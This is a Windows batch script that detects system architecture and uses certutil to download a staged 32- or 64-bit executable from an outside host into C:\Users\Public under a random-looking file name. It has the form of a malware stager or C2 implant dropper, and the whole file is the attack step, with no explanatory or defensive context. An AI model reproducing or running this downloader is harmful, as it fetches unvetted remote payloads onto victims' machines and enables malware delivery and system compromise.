@echo off
setlocal enabledelayedexpansion

set u64="http://test.testcoming.xyz:80/?h=test.testcoming.xyz&p=80&t=ws&a=w64&stage=true"
set u32="http://test.testcoming.xyz:80/?h=test.testcoming.xyz&p=80&t=ws&a=w32&stage=true"
set v="C:\Users\Public\f528764dws.exe"
del %v%
for /f "tokens=*" %%A in ('wmic os get osarchitecture ^| findstr 64') do (
    set "ARCH=64"
)
if "%ARCH%"=="64" (
    certutil.exe -urlcache -split -f %u64% %v%
) else (
    certutil.exe -urlcache -split -f %u32% %v%
)

rem Download only
exit /b 0